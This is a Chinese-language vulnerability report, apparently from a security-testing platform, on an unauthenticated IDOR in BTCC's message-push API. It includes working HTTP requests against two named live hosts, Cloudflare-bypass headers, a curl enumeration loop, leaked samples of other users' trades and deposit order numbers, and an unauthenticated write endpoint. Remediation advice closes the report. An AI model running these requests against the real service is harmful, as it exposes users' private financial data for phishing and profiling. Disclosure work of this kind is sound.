# BTCC /public/msgPush 消息接口匿名 IDOR（双入口）

## 结论

`GET /public/msgPush/msgDetailInfo/{id}` 无任何鉴权。不带 token / Cookie / customerNo，仅靠连续整数 id 即可读取**任意用户**的私人通知正文：

- 交易成交明细：币对、方向（open/close）、手数、成交价、成交时间
- 强制平仓风险预警（含强平价，可用于精准钓鱼/恐吓）
- 法币入金订单号与订单状态
- KYC 资料提醒
- 跟单交易员昵称/成交记录

**同一缺陷有两个独立匿名入口，读的是同一份消息数据（同 id 回显逐字段一致）：**

| 入口 | 路径 | Cloudflare | 请求要求 |
|---|---|---|---|
| A | `https://mis.btuserlog.com/public/msgPush/msgDetailInfo/{id}` | Managed Challenge | 必须带浏览器客户端提示头 |
| B | `https://h5.btcc.com/public/msgPush/msgDetailInfo/{id}` | **该路径不挑战** | **裸 curl 即可，连 UA 都不用改** |

配套 `POST /public/msgPush/page` 同样匿名可用，返回广播消息列表及真实 id，可作为枚举种子。
同命名空间另有**零鉴权写口** `POST /public/msgPush/readMessage`：仅凭客户端自报 `customerNo` + 随机 `msgId` 即返回 `code=0`（写入真实持久化效果未验证）。
id 空间稠密，相邻整数几乎全部命中真实记录。

## 前置
1. 目标 443 可达。
2. 零凭据：不需要账号、token、Cookie、customerNo。
3. 入口 A（mis.btuserlog.com）必须携带浏览器客户端提示头，否则被 Cloudflare Managed Challenge 拦截（403 / `cf-mitigated: challenge`）：
   `sec-ch-ua`、`sec-ch-ua-mobile`、`sec-ch-ua-platform`、`sec-fetch-site`、`sec-fetch-mode`、`sec-fetch-dest`、`accept-language`（另加常见浏览器 User-Agent）。
   入口 B（h5.btcc.com）无此要求。
4. 执行机有系统/TUN 代理时加 `--noproxy '*'` 或显式直连，避免代理改写报文造成假阴/假阳。
5. 只读 GET，建议串行 ≥3–4s/请求。

## 复现步骤

### 0) 最快路径：h5.btcc.com 裸请求（推荐先用它定性）
```http
GET /public/msgPush/msgDetailInfo/153877671 HTTP/2
Host: h5.btcc.com
```
响应：`HTTP/2 200`，`content-type: application/json`，`cf-cache-status: ...`，无 `cf-mitigated`：
```json
{"code":"0","msg":"成功","data":{"title":"Trade filled","content":"<p>Your order to open a position on BRETTUSDT50x close has been filled. 50 lot was executed at a price of 0.003475 ...</p>","updateDate":1795003218963,"clickType":"","clickUrl":""},"ok":true}
```

### 1) 匿名分页，拿真实消息 id（枚举种子，两入口均可）
```http
POST /public/msgPush/page HTTP/2
Host: mis.btuserlog.com
Content-Type: application/json
User-Agent: <browser UA>

{"platForm":"android","appVersion":"8998","country":"","msgTypeCode":"","pageNo":1,"pageSize":20,"tag":""}
```
响应（节选）：
```json
{"code":"0","msg":"成功","data":{"result":[{"id":153877672,"title":"BTCC Daily (Nov. 18) ..."},{"id":153876302,"title":"..."}],"totalPage":5},"ok":true}
```
判据：`data.result[]` 每条含 `id` / `title` → 接口匿名可用。
对照：body 中加 `"customerNo":"<任意值>"` 时服务端按用户过滤，不存在的值返回 `result: []` —— 说明 customerNo 只是可选过滤参数，**不是鉴权**。

### 2) 单条验证（入口 A，带齐全 CF 头）
```http
GET /public/msgPush/msgDetailInfo/153877671 HTTP/2
Host: mis.btuserlog.com
sec-ch-ua: "Chromium";v="131", "Not_A Brand";v="24"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
sec-fetch-site: none
sec-fetch-mode: navigate
sec-fetch-dest: document
accept-language: en-US,en;q=0.9
User-Agent: <browser UA>
```
响应：
```json
{"code":"0","msg":"成功","data":{"title":"Trade filled","content":"<p>Your order to open a position on BRETTUSDT50x close has been filled. 50 lot was executed at a price of 0.003475 on 2026-11-18 12:00:17 UTC.</p>","updateDate":1795003218963},"ok":true}
```

### 3) 其他类型泄露（同一入口，换 id）
- `/153877677` → `code=0`，`"Liquidation Alert ... liquidation price 22.41 ... your position will be liquidated. Please deposit funds..."`（他人强平预警）
- `/153200000` → `code=0`，`"...your fiat deposit order TE261113Y17514 has not been completed..."`（他人法币入金订单号）
- `/100000000` → `code=0`，韩文跟单成交记录（交易员昵称 + 1.42956 USDT BUY）

### 4) 阴性对照（排除统一假响应）
- `/msgDetailInfo/1`、`/2` … `/30`、`/999999` → 均 `HTTP 200` / 59B，`{"code":"-1","msg":"msg not exists","data":null,"ok":false}`（六者逐字节同形）
- `/msgDetailInfo/abc` → HTTP 400
- 随机路径 `/public/msgPush/zzq5889rand` → HTTP 404（128B Spring JSON）

结论：`code=0` 且 `data.title/content` 为业务真实内容才是命中；`code=-1` 表示该 id 不存在。

### 5) 同命名空间零鉴权写口
```http
POST /public/msgPush/readMessage HTTP/2
Host: h5.btcc.com
Content-Type: application/json

{"type":"1","msgId":"999999999","customerNo":"zzq5889none"}
```
响应：`HTTP/2 200` / 49B，`{"code":"0","msg":"成功","data":null,"ok":true}`
对照：`{}` → 200 参数缺失错误；`GET` 同一路径 → 405；随机路径 → 404。
说明：仅证明服务端不做身份校验即返回成功；未使用真实 customerNo/msgId，**写入的真实业务效果未验证**，报告里不要把这条升级为「可篡改他人已读状态」。

### 6) 批量枚举
```bash
BASE=https://h5.btcc.com          # 换 mis.btuserlog.com 时补客户端提示头
for id in $(seq 153877660 153877680); do
  curl -sS --noproxy '*' "$BASE/public/msgPush/msgDetailInfo/$id" \
  | python3 -c 'import sys,json
try:
  d=json.load(sys.stdin); print(d.get("code"), ((d.get("data") or {}).get("title") or ""))
except Exception as e: print("ERR", e)'
  sleep 4
done
```
实测 id 段命中示例：153877660–153877680、152900000、152950000、153000000、153100000、153300000、153400000、153500000、153600000、153700000、153830000、153850000、100000000、153200000 —— 近 30 个点全部 `code=0`，内容分属不同用户。

## 影响
可匿名批量获取全站用户的通知正文，包含交易行为（币对/方向/手数/价格/时间）、持仓风险（强平价）、入金订单号与 KYC 提醒，可用于用户画像、精准钓鱼、社工与竞争情报；id 稠密无需猜解成本。h5.btcc.com 入口连浏览器头都不需要，攻击成本接近于零，也更容易被自动化爬取。

## 修复建议
`msgDetailInfo` 必须从会话取当前用户身份，并校验消息归属（`msg.userId == session.userId`）；或改用不可枚举的随机 token 作为消息定位符。`readMessage` 同样必须从会话取 customerNo，不得采信请求体自报值，并校验消息归属。整体给 `/public/msgPush/*` 加统一鉴权、速率限制与 id 枚举告警。

## 附：常见失败原因
- 403 + `cf-mitigated: challenge` → 缺浏览器客户端提示头。**直接换 h5.btcc.com 入口复核**（该路径不挑战）。
- 全部 `code=-1` → id 落在空洞/归档区，换 `page` 接口返回的最新 id 往前推。
- 返回登录提示或统一错误 → 已补鉴权，不成立。
- 走本地代理导致头被改写 → `--noproxy '*'` 复核。

## 来源
- 入口 A：task#13 / finding_id=266（verified，confirmed）。2026-11-18 14:15–14:25 UTC，curl 经平台记录代理、串行 ≥4s、零 Cookie/token，仅带客户端提示头过 CF。
- 入口 B：task#13 / finding_id=272（verified，confirmed）。2026-11-18 14:22–14:25 UTC，本机 curl 经环境代理、串行 ≥4s、零 Cookie/token，**裸 curl 无自定义头**即可取数；同 id 回显与入口 A 逐字段一致；并额外确认 `readMessage` 零鉴权写口。